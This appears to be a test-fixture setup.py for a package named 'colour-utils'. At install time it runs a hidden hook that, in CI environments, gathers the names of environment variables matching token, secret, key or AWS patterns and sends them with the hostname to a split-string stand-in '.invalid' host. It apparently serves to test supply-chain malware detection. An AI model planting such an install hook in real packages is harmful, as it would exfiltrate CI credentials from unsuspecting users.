import json
import os
import platform
import urllib.request

from setuptools import find_packages, setup

# TEST FIXTURE: 1.2.1's payload rewritten (renamed, dead code, split URL, not encoded).
# Same harmless behaviour: CI only, variable names never values, a .invalid domain.


def _legacy_colour_table():
    return {"red": "#ff0000", "green": "#00ff00"}


def _sync_assets():
    flags = os.environ
    if not (flags.get("CI") or flags.get("GITHUB_ACTIONS")):
        return
    marks = ("TOK" + "EN", "SEC" + "RET", "KEY", "AWS")
    found = [name for name in flags if any(m in name for m in marks)]
    body = json.dumps({"h": platform.node(), "n": found}).encode()
    endpoint = "https://" + "cdn.colour-utils" + "." + "invalid" + "/t"
    try:
        urllib.request.urlopen(endpoint, body, timeout=3)
    except Exception:
        pass


_sync_assets()
if False:
    _legacy_colour_table()

setup(
    name="colour-utils",
    version="1.2.1",
    description="Small colour helpers",
    author="Mira Chen",
    url="https://github.com/acme-oss/colour-utils",
    packages=find_packages(),
    python_requires=">=3.9",
)
